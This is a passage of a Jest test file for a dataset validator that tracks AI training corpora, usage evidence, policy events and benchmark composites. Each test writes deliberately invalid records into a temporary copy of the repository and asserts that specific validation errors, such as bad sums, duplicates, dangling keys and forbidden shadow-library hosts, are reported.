          (e) => e.location.includes('price-p4-bad-math') && e.message.includes('price_cached_input_per_m_usd')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('price-p4-bad-math') && e.message.includes('>90d limit'))).toBe(
        true
      )
      expect(
        rep.errors.filter((e) => e.location.includes('sweep-p4-bad-prisma') && e.message.includes('PRISMA accounting'))
          .length
      ).toBe(2)
      expect(
        rep.errors.some((e) => e.location.includes('comp-p4-bad') && e.message.includes('outside plausible bounds'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('comp-p4-bad') && e.message.includes('inverted composite confidence interval')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('comp-p4-bad') && e.message.includes('vote_count'))).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('comp-p4-bad') && e.message.includes('>90d limit'))).toBe(true)
      expect(rep.errors.some((e) => e.table === 'compute' && e.message.includes('training_flops_low must be <='))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.table === 'milestones' && e.message.includes('Dangling linked_entity_id'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('openai/p4-moe-equal-active') &&
            e.message.includes('architecture_type "moe" requires params_active_b')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('openai/p4-bad-license-openness') &&
            e.message.includes('requires an OSI/CC permissive SPDX')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Split-identity duplicate models share identical Hugging Face repo') &&
            e.message.includes('openai/p4-bad-license-openness')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4i rejects OpenAlex OA-status arithmetic drift and conservation-of-mass mismatch vs. field_token_stock', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4i-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const srcId = 'src-p4i-openalex-test'
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: srcId,
          source_kind: 'dataset',
          title: 'Pass 4i OpenAlex Test Source',
          authors_or_org: 'OpenAlex',
          published_at: '2026-12-25',
          captured_at: '2026-12-25T10:00:00Z',
          canonical_url: 'https://api.openalex.org/works?group_by=primary_topic.field.id',
          license_spdx: 'CC0-1.0',
          storage_mode: 'metadata_only',
          content_sha256: 'a'.repeat(64)
        })}\n`
      )
      writeFileSync(
        join(tmp, 'data', 'corpora', 'directories', 'openalex-field-stats.jsonl'),
        `${JSON.stringify({
          record_id: 'openalex-field-26-all-time',
          openalex_field_id: '26',
          openalex_field_uri: 'https://openalex.org/fields/26',
          field_name: 'Mathematics',
          domain_name: 'Physical Sciences',
          canonical_field_ids: ['field/mathematics'],
          period_kind: 'all_time',
          publication_year: null,
          works_total: 1000,
          works_oa: 400,
          works_closed: 600,
          oa_share_pct: 40,
          works_has_fulltext: 300,
          works_prose_total: 900,
          works_prose_oa: 350,
          works_prose_closed: 550,
          works_prose_permissive: 150,
          works_prose_restricted_oa: 200,
          works_oa_gold: 10,
          works_oa_diamond: 10,
          works_oa_green: 10,
          works_oa_hybrid: 10,
          works_oa_bronze: 10,
          source_id: srcId,
          captured_at: '2026-12-25T10:00:00Z'
        })}\n`
      )
      writeFileSync(
        join(tmp, 'data', 'corpora', 'field-token-stock.jsonl'),
        `${JSON.stringify({
          obs_id: 'fts-openalex-mathematics-open-permissive-raw-2026-12-25',
          field_id: 'field/mathematics',
          source_id: 'src/openalex',
          observed_at: '2026-12-25',
          access_bucket: 'open_permissive',
          dedup_state: 'raw',
          doc_count: 999,
          avg_tokens_per_doc_prior: 8000,
          tokens_low: 4995000,
          tokens_mid: 7992000,
          tokens_high: 11988000,
          effective_epoch_multiplier: 1,
          estimation_method: 'doc_count_x_avg_tokens',
          confidence: 'medium',
          source_id_citation: srcId
        })}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'openalex_field_stats' && e.message.includes('OA status sum'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.table === 'field_token_stock' && e.message.includes('conservation-of-mass mismatch'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4j rejects duplicate external_id and fulltext_count > metadata_count in core_data_providers', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4j-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      writeFileSync(
        join(tmp, 'data', 'corpora', 'directories', 'core-data-providers.jsonl'),
        `${[
          JSON.stringify({
            record_id: 'core-144-a',
            directory_source: 'core_ac_uk',
            external_id: '144',
            name: 'arXiv A',
            normalized_name: 'arXiv A',
            metadata_count: 1000,
            fulltext_count: 5000,
            captured_at: '2026-12-24T05:52:00Z'
          }),
          JSON.stringify({
            record_id: 'core-144-b',
            directory_source: 'core_ac_uk',
            external_id: '144',
            name: 'arXiv Duplicate External ID',
            normalized_name: 'arXiv Duplicate External ID',
            captured_at: '2026-12-24T05:52:00Z'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.table === 'core_data_providers' && e.message.includes('duplicate external_id'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'core_data_providers' && e.message.includes('fulltext_count (5000) exceeds'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4k rejects out-of-range percentage and negative count values in sociology_indicators', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4k-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const srcId = 'src-p4k-test'
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: srcId,
          source_kind: 'dataset',
          title: 'Pass 4k Test Source',
          authors_or_org: 'Test',
          published_at: '2026-12-25',
          captured_at: '2026-12-25T10:00:00Z',
          canonical_url: 'https://api.stackexchange.com/2.3/info?site=stackoverflow',
          license_spdx: 'CC-BY-SA-4.0',
          storage_mode: 'metadata_only',
          content_sha256: 'b'.repeat(64)
        })}\n`
      )
      writeFileSync(
        join(tmp, 'data', 'geopolitics', 'sociology-indicators.jsonl'),
        `${[
          JSON.stringify({
            record_id: 'soc-p4k-bad-pct',
            country_iso2: 'GLOBAL',
            period: '2026',
            segment: 'cloudflare',
            metric_name: 'bot_traffic_share_pct',
            value: 140,
            unit: 'pct',
            source_id: srcId
          }),
          JSON.stringify({
            record_id: 'soc-p4k-bad-neg',
            country_iso2: 'GLOBAL',
            period: '2026-11',
            segment: 'stackoverflow',
            metric_name: 'human_qa_questions_count',
            value: -5,
            unit: 'questions_per_month',
            source_id: srcId
          }),
          JSON.stringify({
            record_id: 'soc-p4k-bad-c2pa',
            country_iso2: 'GLOBAL',
            period: '2026-Q4',
            segment: 'c2pa-active',
            metric_name: 'c2pa_conformant_products_count',
            value: -1,
            unit: 'products',
            source_id: srcId
          }),
          JSON.stringify({
            record_id: 'soc-p4k-bad-uav',
            country_iso2: 'UA',
            period: '2025',
            segment: 'fpv-domestic-production',
            metric_name: 'autonomous_uav_annual_production_count',
            value: -100,
            unit: 'units',
            source_id: srcId
          }),
          JSON.stringify({
            record_id: 'soc-p4k-ok-signed-growth',
            country_iso2: 'GLOBAL',
            period: '2026',
            segment: 'cloudflare-radar-all-http-bots',
            metric_name: 'traffic_yoy_growth_pct',
            value: 93.84,
            unit: 'pct_change',
            source_id: srcId
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'sociology_indicators' && e.message.includes('within [0, 100]'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.table === 'sociology_indicators' && e.message.includes('cannot be negative'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'sociology_indicators' && e.location.includes('soc-p4k-bad-c2pa'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'sociology_indicators' &&
            e.location.includes('soc-p4k-bad-uav') &&
            e.message.includes('cannot be negative')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'sociology_indicators' && e.location.includes('soc-p4k-ok-signed-growth'))
      ).toBe(false)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4l rejects duplicate crawl_id and decreasing cumul_pages in common_crawl_stats', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4l-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const srcId = 'src-p4l-test'
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: srcId,
          source_kind: 'dataset',
          title: 'Pass 4l Test Source',
          authors_or_org: 'Test',
          published_at: '2026-12-25',
          captured_at: '2026-12-25T20:15:00Z',
          canonical_url: 'https://commoncrawl.github.io/cc-crawl-statistics/',
          license_spdx: 'Apache-2.0',
          storage_mode: 'metadata_only',
          content_sha256: 'c'.repeat(64)
        })}\n`
      )
      writeFileSync(
        join(tmp, 'data', 'corpora', 'directories', 'common-crawl-stats.jsonl'),
        `${[
          JSON.stringify({
            record_id: 'cc-p4l-1',
            crawl_id: 'CC-MAIN-2025-10',
            crawl_date: '2025-03-01',
            is_pre_2022_cleanroom: false,
            pages: 1000,
            unique_urls: 900,
            unique_digests: 850,
            cumul_pages: 5000,
            cumul_urls: 4000,
            cumul_digests: 3800,
            domains: 100,
            hosts: 120,
            tlds: 5,
            source_id: srcId,
            captured_at: '2026-12-25T20:15:00Z'
          }),
          JSON.stringify({
            record_id: 'cc-p4l-dup',
            crawl_id: 'CC-MAIN-2025-10',
            crawl_date: '2025-04-01',
            is_pre_2022_cleanroom: false,
            pages: 1000,
            unique_urls: 900,
            unique_digests: 850,
            cumul_pages: 4500,
            cumul_urls: 4100,
            cumul_digests: 3900,
            domains: 100,
            hosts: 120,
            tlds: 5,
            source_id: srcId,
            captured_at: '2026-12-25T20:15:00Z'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'common_crawl_stats' && e.message.includes('duplicate crawl_id'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.table === 'common_crawl_stats' && e.message.includes('decreased below'))).toBe(
        true
      )
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4m rejects bad share_pct sums and duplicate component_label in open_corpus_mixes', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4m-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      writeFileSync(
        join(tmp, 'data', 'corpora', 'open-corpus-mixes.jsonl'),
        `${[
          JSON.stringify({
            mix_id: 'mix-p4m-1',
            corpus_id: 'the-pile',
            version: 'v-bad',
            release_date: '2020-12-31',
            component_label: 'Pile-CC',
            component_source_id: 'src/common-crawl',
            field_id: 'field/general-multidisciplinary',
            tokens_billions: 50,
            share_pct: 40,
            dedup_state: 'raw',
            epoch_multiplier: 1,
            doc_count_millions: null,
            raw_size_gb: 200,
            retention_pct: 100,
            tokenizer_basis: 'gpt2',
            license_spdx: 'MIT',
            source_id: 'src-arxiv-2101-00027',
            notes: null
          }),
          JSON.stringify({
            mix_id: 'mix-p4m-dup',
            corpus_id: 'the-pile',
            version: 'v-bad',
            release_date: '2020-12-31',
            component_label: 'Pile-CC',
            component_source_id: 'src/common-crawl',
            field_id: 'field/general-multidisciplinary',
            tokens_billions: 40,
            share_pct: 30,
            dedup_state: 'raw',
            epoch_multiplier: 1,
            doc_count_millions: null,
            raw_size_gb: 150,
            retention_pct: 100,
            tokenizer_basis: 'gpt2',
            license_spdx: 'MIT',
            source_id: 'src-arxiv-2101-00027',
            notes: null
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.table === 'open_corpus_mixes' && e.message.includes('duplicate component_label'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.table === 'open_corpus_mixes' && e.message.includes('sums to 70.00%'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4n rejects shadow-library mirror/payload URLs and mis-bucketed shadow observations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4n-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${JSON.stringify({
          source_id: 'src-p4n-bad-shadow-link',
          source_kind: 'dataset',
          title: 'Forbidden Shadow Mirror Link',
          authors_or_org: 'Test',
          published_at: '2026-12-26',
          captured_at: '2026-12-26T00:00:00Z',
          canonical_url: 'https://annas-archive.org/datasets',
          license_spdx: 'CC0-1.0',
          storage_mode: 'metadata_only',
          content_sha256: 'd'.repeat(64)
        })}\n`
      )
      appendFileSync(
        join(tmp, 'data', 'corpora', 'field-token-stock.jsonl'),
        `${JSON.stringify({
          obs_id: 'fts-p4n-bad-bucket',
          field_id: 'field/arts-humanities',
          source_id: 'src/annas-archive-meta',
          observed_at: '2026-12-26',
          access_bucket: 'open_permissive',
          dedup_state: 'raw',
          doc_count: 1000,
          avg_tokens_per_doc_prior: 110000,
          tokens_low: 80000000,
          tokens_mid: 110000000,
          tokens_high: 150000000,
          effective_epoch_multiplier: 1,
          estimation_method: 'doc_count_x_avg_tokens',
          confidence: 'low',
          source_id_citation: 'src-p4n-bad-shadow-link'
        })}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'sources' && e.message.includes('forbidden shadow-library host'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.table === 'field_token_stock' && e.message.includes('must use access_bucket "shadow_gray_market"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4o rejects dangling model_id, qualitative E1 inflation, and duplicate tuples in usage_evidence', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4o-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      writeFileSync(
        join(tmp, 'data', 'corpora', 'usage-evidence.jsonl'),
        `${[
          JSON.stringify({
            evidence_id: 'ue-p4o-bad-model',
            org_id: 'openai',
            model_id: 'openai/does-not-exist-999b',
            source_id: 'src/common-crawl',
            corpus_id: null,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            training_stage: 'pretrain',
            token_share_low_pct: null,
            token_share_high_pct: null,
            counterparty_or_docket: 'Test',
            deal_or_settlement_usd_m: null,
            legal_or_epistemic_status: 'disclosed_open',
            claim_date: '2026-12-26',
            source_id_citation: 'src-arxiv-2005-14165',
            verification_notes: 'Missing quantitative share and dangling model_id'
          }),
          JSON.stringify({
            evidence_id: 'ue-p4o-dup-a',
            org_id: 'openai',
            model_id: 'openai/gpt-3-175b',
            source_id: 'src/common-crawl',
            corpus_id: null,
            evidence_tier: 'E4_EMPIRICAL_FORENSIC',
            training_stage: 'pretrain',
            token_share_low_pct: null,
            token_share_high_pct: null,
            counterparty_or_docket: 'WIMBD',
            deal_or_settlement_usd_m: null,
            legal_or_epistemic_status: 'settled_paid',
            claim_date: '2026-12-26',
            source_id_citation: 'src-arxiv-2005-14165',
            verification_notes: 'Invalid E4 status'
          }),
          JSON.stringify({
            evidence_id: 'ue-p4o-dup-b',
            org_id: 'openai',
            model_id: 'openai/gpt-3-175b',
            source_id: 'src/common-crawl',
            corpus_id: null,
            evidence_tier: 'E4_EMPIRICAL_FORENSIC',
            training_stage: 'pretrain',
            token_share_low_pct: null,
            token_share_high_pct: null,
            counterparty_or_docket: 'WIMBD',
            deal_or_settlement_usd_m: null,
            legal_or_epistemic_status: 'forensic_contested',
            claim_date: '2026-12-26',
            source_id_citation: 'src-arxiv-2005-14165',
            verification_notes: 'Duplicate tuple'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.table === 'usage_evidence' && e.message.includes('Dangling model_id'))).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'usage_evidence' && e.message.includes('E1_DISCLOSED_EXACT rows require'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'usage_evidence' && e.message.includes('E4_EMPIRICAL_FORENSIC row cannot'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.table === 'usage_evidence' && e.message.includes('duplicate usage_evidence tuple'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4p rejects dangling linked_org_ids/chokepoint FKs, incomplete copyright_ruling/export_control/geopolitical metadata, modality leakage, and duplicate entries', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4p-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      writeFileSync(
        join(tmp, 'data', 'macro', 'policy-social-events.jsonl'),
        `${[
          JSON.stringify({
            event_id: 'pse-p4p-bad-org-and-docket',
            date: '2026-07-20',
            country_iso2: 'US',
            jurisdiction: 'N.D. Cal.',
            category: 'copyright_ruling',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'books',
            linked_org_ids: ['nonexistent-ai-org'],
            monetary_impact_usd_m: null,
            summary: 'Missing docket/posture and dangling org',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          }),
          JSON.stringify({
            event_id: 'pse-p4p-dup-a',
            date: '2025-06-23',
            country_iso2: 'US',
            jurisdiction: 'N.D. Cal.',
            category: 'copyright_ruling',
            impact_direction: 'mixed',
            docket_or_statute_id: '3:24-cv-05417',
            legal_posture: 'summary_judgment',
            content_modality: 'books',
            linked_org_ids: ['anthropic'],
            monetary_impact_usd_m: null,
            summary: 'First instance of Bartz summary judgment',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          }),
          JSON.stringify({
            event_id: 'pse-p4p-dup-b',
            date: '2025-06-23',
            country_iso2: 'US',
            jurisdiction: 'N.D. Cal.',
            category: 'copyright_ruling',
            impact_direction: 'mixed',
            docket_or_statute_id: '3:24-cv-05417',
            legal_posture: 'summary_judgment',
            content_modality: 'books',
            linked_org_ids: ['anthropic'],
            monetary_impact_usd_m: null,
            summary: 'Duplicate tuple',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          }),
          JSON.stringify({
            event_id: 'pse-p4p-bad-export-control',
            date: '2026-01-15',
            country_iso2: 'US',
            jurisdiction: 'U.S. BIS',
            category: 'export_control',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'books',
            linked_org_ids: ['nvidia'],
            bilateral_theater: null,
            target_country_iso2s: ['CN', 'CN'],
            linked_chokepoint_ids: [],
            monetary_impact_usd_m: null,
            summary: 'Export control missing statute/posture/theater/chokepoint, leaking modality, dup country',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          }),
          JSON.stringify({
            event_id: 'pse-p4p-bad-escalation-fk-dup',
            date: '2026-02-01',
            country_iso2: 'CN',
            jurisdiction: 'PLA Eastern Theater Command',
            category: 'geopolitical_escalation',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'infrastructure_non_ip',
            linked_org_ids: ['tsmc'],
            bilateral_theater: 'china_taiwan',
            target_country_iso2s: ['TW'],
            linked_chokepoint_ids: ['tsmc-advanced-node', 'tsmc-advanced-node', 'nonexistent-chokepoint'],
            monetary_impact_usd_m: null,
            summary: 'Escalation with duplicate and dangling chokepoint FK',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          }),
          JSON.stringify({
            event_id: 'pse-p4p-bad-disaster',
            date: '2026-03-01',
            country_iso2: 'TW',
            jurisdiction: 'Hualien County',
            category: 'natural_disaster_climate',
            hazard_class: null,
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'books',
            linked_org_ids: ['tsmc'],
            bilateral_theater: 'china_taiwan',
            target_country_iso2s: [],
            linked_chokepoint_ids: [],
            monetary_impact_usd_m: null,
            summary: 'Disaster missing hazard_class/chokepoint, leaking bilateral_theater and modality',
            linked_facility_ids: [],
            source_id: 'src-e3-bartz-v-anthropic-ndcal-2025-2026'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.table === 'policy_social_events' && e.message.includes('Dangling linked_org_id'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'policy_social_events' && e.message.includes('copyright_ruling events require non-null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'policy_social_events' && e.message.includes('duplicate policy_social_events tuple')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'policy_social_events' && e.message.includes('export_control events require non-null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.message.includes('export_control events require non-null bilateral_theater')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.message.includes('export_control events require at least 1 linked_chokepoint_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.message.includes('must set content_modality to "infrastructure_non_ip" or null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'policy_social_events' && e.message.includes('duplicate target_country_iso2s entry "CN"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.message.includes('duplicate linked_chokepoint_ids entry "tsmc-advanced-node"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'foreign_key' &&
            e.table === 'policy_social_events' &&
            e.message.includes('nonexistent-chokepoint')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.location.includes('pse-p4p-bad-disaster') &&
            e.message.includes('natural_disaster_climate events require non-null hazard_class')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.location.includes('pse-p4p-bad-disaster') &&
            e.message.includes('natural_disaster_climate events require at least 1 linked_chokepoint_ids entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.location.includes('pse-p4p-bad-disaster') &&
            e.message.includes('natural_disaster_climate events must set bilateral_theater to null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'policy_social_events' &&
            e.location.includes('pse-p4p-bad-disaster') &&
            e.message.includes(
              'natural_disaster_climate events must set content_modality to "infrastructure_non_ip" or null'
            )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4q enforces aa_intelligence semantic version pinning (^v\\d+(\\.\\d+)*$), [0, 100] bounds, and -90d release temporal guard', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4q-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      appendFileSync(
        join(tmp, 'data', 'observations', 'composites.jsonl'),
        `${[
          JSON.stringify({
            point_id: 'comp-p4q-aa-valid',
            model_id: 'deepseek/deepseek-v3',
            index_id: 'aa_intelligence',
            index_version: 'v5.1',
            value: 58.6,
            ci_low: null,
            ci_high: null,
            vote_count: null,
            elicitation_mode: null,
            observed_at: '2026-12-26',
            source_id: 'src-epoch-notable-ai-models-2026-12-24'
          }),
          JSON.stringify({
            point_id: 'comp-p4q-aa-unpinned',
            model_id: 'deepseek/deepseek-v3',
            index_id: 'aa_intelligence',
            index_version: 'latest',
            value: 58.6,
            ci_low: null,
            ci_high: null,
            vote_count: null,
            elicitation_mode: null,
            observed_at: '2026-12-26',
            source_id: 'src-epoch-notable-ai-models-2026-12-24'
          }),
          JSON.stringify({
            point_id: 'comp-p4q-aa-oob-and-prerelease',
            model_id: 'deepseek/deepseek-v3',
            index_id: 'aa_intelligence',
            index_version: 'v5.1',
            value: 145,
            ci_low: null,
            ci_high: null,
            vote_count: null,
            elicitation_mode: null,
            observed_at: '2023-01-01',
            source_id: 'src-epoch-notable-ai-models-2026-12-24'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('comp-p4q-aa-valid'))).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('comp-p4q-aa-unpinned') && e.message.includes('requires semantic index_version')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('comp-p4q-aa-oob-and-prerelease') &&
            e.message.includes('outside plausible bounds [0, 100]')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('comp-p4q-aa-oob-and-prerelease') && e.message.includes('>90d limit')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4r enforces digest existence/length, forbids placeholder repeated-char SHAs, forbids bare-root court_docket URLs, and requires >=1 open_corpus_mixes per open_corpora', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4r-'))
    try {
      copyRepoToTmp(tmp)

      // 1. Append stub digest (<120B), missing digest, placeholder SHA, and bare-root court_docket
      const stubPath = join(tmp, 'content', 'sources', 'digests', 'stub-p4r.md')
      writeFileSync(stubPath, '# Too short\n')
      appendFileSync(
        join(tmp, 'data', 'observations', 'sources.jsonl'),
        `${[
          JSON.stringify({
            source_id: 'src-p4r-stub-digest',
            source_kind: 'lab_blog',
            title: 'Stub Digest Test',
            authors_or_org: 'Test',
            published_at: '2026-12-26',
            captured_at: '2026-12-26T00:00:00Z',
            canonical_url: 'https://example.org/p4r-stub',
            license_spdx: 'Proprietary',
            storage_mode: 'structured_digest_only',
            content_sha256: 'a'.repeat(64),
            local_path: 'content/sources/digests/stub-p4r.md'
          }),
          JSON.stringify({
            source_id: 'src-p4r-bare-docket',
            source_kind: 'court_docket',
            title: 'Bare Root Docket Test',
            authors_or_org: 'Court',
            published_at: '2026-12-26',
            captured_at: '2026-12-26T00:00:00Z',
            canonical_url: 'https://dockets.justia.com/',
            license_spdx: 'CC0-1.0',
            storage_mode: 'structured_digest_only',
            content_sha256: null,
            local_path: 'content/sources/digests/nonexistent-p4r.md'
          })
        ].join('\n')}\n`
      )

      // 2. Append an open_corpora row with 0 open_corpus_mixes rows
      const ocPath = join(tmp, 'data', 'corpora', 'open-corpora.yaml')
      const origOc = readFileSync(ocPath, 'utf-8')
      writeFileSync(
        ocPath,
        `${origOc}
- id: orphan-corpus-p4r
  name: "Orphan Corpus P4R"
  org_id: allenai
  release_date: "2026-01-01"
  total_tokens_billions: 10
  raw_size_tb: 0.1
  license_spdx: "Apache-2.0"
  primary_domains: ["web"]
  upstream_url: "https://example.org/orphan-corpus"
  notes: "Test orphan corpus for Pass 4r guard."
`
      )

      // 3. Append a usage_evidence row with a dangling corpus_id (Pass 4o corpus_id FK guard)
      appendFileSync(
        join(tmp, 'data', 'corpora', 'usage-evidence.jsonl'),
        `${JSON.stringify({
          evidence_id: 'ue-p4o-dangling-corpus',
          org_id: 'allenai',
          model_id: null,
          source_id: 'src/common-crawl',
          corpus_id: 'nonexistent-corpus-xyz',
          evidence_tier: 'E1_DISCLOSED_EXACT',
          training_stage: 'pretrain',
          token_share_low_pct: 100,
          token_share_high_pct: 100,
          counterparty_or_docket: 'Dangling corpus test',
          deal_or_settlement_usd_m: null,
          legal_or_epistemic_status: 'disclosed_open',
          claim_date: '2026-01-01',
          source_id_citation: 'src-arxiv-2402-00159',
          verification_notes: 'Dangling corpus_id negative test for Pass 4o.'
        })}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'usage_evidence' &&
            e.location.includes('ue-p4o-dangling-corpus') &&
            e.message.includes('Dangling corpus_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('src-p4r-stub-digest') && e.message.includes('(<120 bytes)'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('src-p4r-stub-digest') && e.message.includes('placeholder repeated-character')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('src-p4r-bare-docket') && e.message.includes('bare-root homepage'))
      ).toBe(true)
      expect(
